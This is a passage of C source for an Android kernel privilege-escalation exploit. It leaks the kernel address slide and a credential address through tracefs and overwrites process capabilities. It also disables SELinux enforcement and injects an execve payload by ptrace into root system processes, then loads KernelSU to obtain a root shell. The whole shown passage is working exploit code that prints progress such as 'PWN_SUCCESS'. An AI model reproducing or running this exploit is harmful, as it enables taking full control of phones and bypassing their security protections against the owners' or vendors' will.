			char name[64] = { 0 }, cmdline[256] = { 0 };
			int uid = -1, seccomp = -1, rank = 1000;
			unsigned int i;
			FILE *f;
			char cmd_path[64];
			ssize_t size;

			if (entry->d_name[0] < '0' || entry->d_name[0] > '9')
				continue;
			pid = (pid_t)strtol(entry->d_name, &end, 10);
			if (*end != '\0' || pid <= 1 || pid == me)
				continue;
			uar_read_status_field(pid, &uid, &seccomp, name,
					      sizeof(name));
			if (uid != 0 || seccomp != 0 ||
			    !strcmp(name, "adbd") || !strcmp(name, "init") ||
			    !strcmp(name, "ueventd") ||
			    !strcmp(name, "vivo_daemon") ||
			    !strcmp(name, "thermal-engine"))
				continue;
			snprintf(cmd_path, sizeof(cmd_path),
				 "/proc/%d/cmdline", (int)pid);
			f = fopen(cmd_path, "r");
			if (f == NULL)
				continue;
			size = fread(cmdline, 1, sizeof(cmdline) - 1, f);
			fclose(f);
			if (size <= 0)
				continue;
			for (i = 0; i < sizeof(preferred) /
					     sizeof(preferred[0]); i++) {
				if (!strcmp(name, preferred[i])) {
					rank = (int)i;
					break;
				}
			}
			if (pass == 0 && rank == 1000)
				continue;
			if (pass == 1 && rank != 1000)
				continue;
			if (count < sizeof(list) / sizeof(list[0])) {
				list[count].pid = pid;
				list[count].rank = rank;
				snprintf(list[count].name, sizeof(list[count].name),
					 "%s", name);
				snprintf(list[count].cmdline,
					 sizeof(list[count].cmdline), "%s",
					 cmdline);
				count++;
			}
		}
		closedir(directory);
		while (done < count) {
			unsigned int best = count, i;

			for (i = 0; i < count; i++) {
				if (used[i])
					continue;
				if (best == count ||
				    list[i].rank < list[best].rank)
					best = i;
			}
			if (best == count)
				break;
			used[best] = true;
			done++;
			printf("[*] ptrace target pid=%d name=%s cmd=%s\n",
			       (int)list[best].pid, list[best].name,
			       list[best].cmdline);
			if (uar_inject_execve(list[best].pid, argv[0], argv) == 0) {
				for (i = 0; i < 100; i++) {
					if (access(UAR_ROOT_MARKER_PATH, R_OK) == 0) {
						printf("[+] root payload pid=%d name=%s\n",
						       (int)list[best].pid,
						       list[best].name);
						return true;
					}
					usleep(10000);
				}
			}
		}
	}
	return false;
}

static int uar_exploit(void)
{
	struct sock_filter *program;
	uint64_t cred = 0;
	unsigned int i;
	struct {
		int kind;
		uint64_t addr;
		uint32_t desired;
	} ops[24];
	unsigned int nops = 0;
	int failed = 0;

	if (uar_kernel_module_live("kernelsu")) {
		int ready = uar_kernel_module_ready("kernelsu") &&
			    access("/system/bin/su", X_OK) == 0;
		printf("[+] kernelsu already active (skip)\n");
		printf("[*] module_live=1 module_ready=%d enforce=%d\n",
		       ready, uar_enforce_read());
		return ready ? 0 : 10;
	}
	(void)uar_prepare_runtime_files();
	{
		unsigned int stage_try;

		for (stage_try = 0; stage_try < 80U; stage_try++) {
			if (uar_stage_ksud_from_apk() == 0)
				break;
			if (stage_try == 0)
				printf("[*] ksud not ready; waiting for package manager...\n");
			usleep(250000);
		}
		if (!uar_ksud_ready) {
			printf("[!] ksud staging failed; abort\n");
			return 1;
		}
	}

	program = calloc(UAR_FILTER_INSNS, sizeof(*program));
	if (!program)
		return 1;
	if (uar_build_filter(program, uar_pay_insns)) {
		printf("[!] uar_build_filter failed\n");
		return 1;
	}
	if (uar_trace_prepare() != 0) {
		printf("[!] tracefs prepare failed\n");
		return 6;
	}
	{
		uint64_t slide = 0;

		if (uar_trace_leak_self(&slide, &cred) != 0) {
			printf("[!] tracefs slide/cred leak failed\n");
			return 2;
		}
		uar_slide = slide;
		uar_text_base = UAR_TEXT_BASE + slide;
		printf("[+] slide=%#llx cred=%#llx (tracefs prepare_creds)\n",
		       (unsigned long long)slide,
		       (unsigned long long)cred);
	}
	{
		int r1 = uar_trace_wr(
			UAR_TRACE_PATH "/events/kmem/rss_stat/trigger",
			"!enable_event:kmem:kmem_cache_alloc\n");
		int r2 = uar_trace_wr(
			UAR_TRACE_PATH "/events/kmem/rss_stat/trigger",
			"!enable_event:kmem:kmalloc\n");
		int r3 = uar_trace_wr(
			UAR_TRACE_PATH "/events/kmem/rss_stat/trigger",
			"disable_event:kmem:kmem_cache_alloc\n");
		int r4 = uar_trace_wr(
			UAR_TRACE_PATH "/events/kmem/rss_stat/trigger",
			"disable_event:kmem:kmalloc\n");

		uar_trace_kick();
		printf("[*] trace quiet rc=%d,%d,%d,%d\n", r1, r2, r3, r4);
	}

#define UAR_ADD_OP(k, a, d) \
	do { \
		ops[nops].kind = (k); \
		ops[nops].addr = (a); \
		ops[nops].desired = (d); \
		nops++; \
	} while (0)

	UAR_ADD_OP(UAR_WR_CAP_EFF_LO, cred + uar_off_cred_cap_eff,
		   0xffffff00U);
	if (uar_enforce_read() == 1)
		UAR_ADD_OP(UAR_WR_SELINUX,
			   uar_reloc(uar_stock_selinux_state, uar_slide) +
			   uar_off_selinux_enforcing, 0U);
#undef UAR_ADD_OP

	printf("[*] plan: %u write(s), cred=%#llx enforce=%d\n", nops,
	       (unsigned long long)cred, uar_enforce_read());
	for (i = 0; i < nops; i++) {
		printf("[*] write[%u/%u] kind=%d addr=%#llx want=%#x\n",
		       i + 1, nops, ops[i].kind,
		       (unsigned long long)ops[i].addr, ops[i].desired);
		if (uar_do_write(program, ops[i].kind, ops[i].addr,
				 ops[i].desired)) {
			printf("[!] write failed kind=%d addr=%#llx\n",
			       ops[i].kind,
			       (unsigned long long)ops[i].addr);
			failed++;
		}
	}
	{
		uint64_t inh = 0, prm = 0, eff = 0;

		(void)uar_get_caps(&inh, &prm, &eff);
		printf("[*] cred=%#llx uid=%u euid=%u cap_inh=%#llx "
		       "cap_prm=%#llx cap_eff=%#llx enforce=%d\n",
		       (unsigned long long)cred, (unsigned)getuid(),
		       (unsigned)geteuid(), (unsigned long long)inh,
		       (unsigned long long)prm, (unsigned long long)eff,
		       uar_enforce_read());
	}
	if (failed) {
		printf("[!] credential writes incomplete (failed=%d)\n", failed);
		return 4;
	}
	if (!uar_root_via_ptrace()) {
		printf("[!] ptrace root payload injection failed\n");
		return 8;
	}
	printf("[+] PWN_SUCCESS\n");
	{
		int i;
		int live = 0;
		int ready = 0;

		for (i = 0; i < 600; i++) {
			live = uar_kernel_module_live("kernelsu");
			ready = uar_kernel_module_ready("kernelsu") &&
				access("/system/bin/su", X_OK) == 0;
			if (ready)
				break;
			usleep(100000);
		}
		printf("[*] module_live=%d module_ready=%d enforce=%d\n",
		       live, ready, uar_enforce_read());
		if (ready)
			printf("[+] KSU_LOADED\n");
		return ready ? 0 : 10;
	}
}

static int uar_preflight(void)
{
	struct stat st;
	int rc;
	unsigned char *buf = NULL;
	size_t len = 0;
	int patched_hits = 0;

	(void)uar_prepare_runtime_files();
	rc = uar_stage_ksud_from_apk();
	printf("[preflight] ksud stage rc=%d ready=%d\n", rc, uar_ksud_ready);
	if (stat(UAR_KSKUD_STAGE_PATH, &st) == 0)
		printf("[preflight] staged=%s size=%lld mode=%o\n",
		       UAR_KSKUD_STAGE_PATH, (long long)st.st_size,
		       (unsigned)(st.st_mode & 07777));
	else
		printf("[preflight] staged file missing errno=%d\n", errno);
	buf = uar_read_whole(UAR_KSKUD_STAGE_PATH, &len);
	if (buf) {
		static const char repl[] = "/data/local/tmp/kptr_restrict2";
		size_t rlen = sizeof(repl) - 1;
		size_t i;

		for (i = 0; i + rlen <= len; i++) {
			if (memcmp(buf + i, repl, rlen) == 0) {
				patched_hits++;
				i += rlen - 1;
			}
		}
		free(buf);
	}
	printf("[preflight] staged size=%zu kptr_patched=%d\n", len,
	       patched_hits);
	printf("[preflight] access: triggerW=%d traceW=%d rawR=%d "
	       "enforceW=%d module=%d kptr=%d enforce=%d\n",
	       access(UAR_TRACE_PATH "/events/kmem/rss_stat/trigger",
		      W_OK) == 0,
	       access(UAR_TRACE_PATH "/trace", W_OK) == 0,
	       access(UAR_TRACE_PATH "/per_cpu/cpu0/trace_pipe_raw",
		      R_OK) == 0,
	       access(UAR_SELINUX_ENFORCE_PATH, W_OK) == 0,
	       uar_kernel_module_live("kernelsu"), uar_kptr_read(),
	       uar_enforce_read());
	return rc == 0 ? 0 : 1;
}

int main(int argc, char **argv)
{
	static const int ignore_sigs[] = {SIGHUP, SIGINT, SIGQUIT, SIGTERM, SIGPIPE};
	unsigned int sig_idx;
	int r;

	setvbuf(stdout, NULL, _IONBF, 0);
	for (sig_idx = 0; sig_idx < sizeof(ignore_sigs) / sizeof(ignore_sigs[0]);
	     sig_idx++)
		signal(ignore_sigs[sig_idx], SIG_IGN);
	if (uar_check_target_kernel() != 0)
		return 13;
	memset(uar_old_payload, 'A', sizeof(uar_old_payload));
	uar_old_payload[0] = 'P';
	if (argc > 1 && strcmp(argv[1], "preflight") == 0)
		return uar_preflight();
	if (argc > 1 && argv[1][0] >= '0' && argv[1][0] <= '9')
		uar_delay_us = (unsigned int)strtoul(argv[1], NULL, 0);
	uar_raise_nofile();
	{
		const char *profile = getenv("UAR_PROFILE");

		if (profile && *profile && uar_load_profile(profile) != 0)
			return 12;
	}
	if (readlink("/proc/self/exe", uar_self_path,
		     sizeof(uar_self_path) - 1) <= 0)
		return 1;
	uar_pin(0);
	r = uar_exploit();
	{
		int ready = uar_kernel_module_ready("kernelsu") &&
			    access("/system/bin/su", X_OK) == 0;

		uar_write_result(ready ? 1 : 0);
	}
	if (uar_quarantine_count > 0) {
		/* Hazardous descriptors must stay open; exiting would close
		 * them and can trigger a panic. Park the engine instead. */
		if (r != 0) {
			int live = uar_kernel_module_live("kernelsu") ? 1 : 0;
			int ready = (uar_kernel_module_ready("kernelsu") &&
				     access("/system/bin/su", X_OK) == 0) ? 1 : 0;

			printf("[!] engine abort rc=%d; %u descriptors quarantined\n",
			       r, uar_quarantine_count);
			printf("[*] module_live=%d module_ready=%d enforce=%d\n",
			       live, ready, uar_enforce_read());
		} else {
			printf("[*] %u descriptors quarantined; process parked\n",
			       uar_quarantine_count);
		}
		uar_terminal_marker();
		for (;;)
			pause();
	}
	if (r == 0)
		uar_terminal_marker();
	return r;
}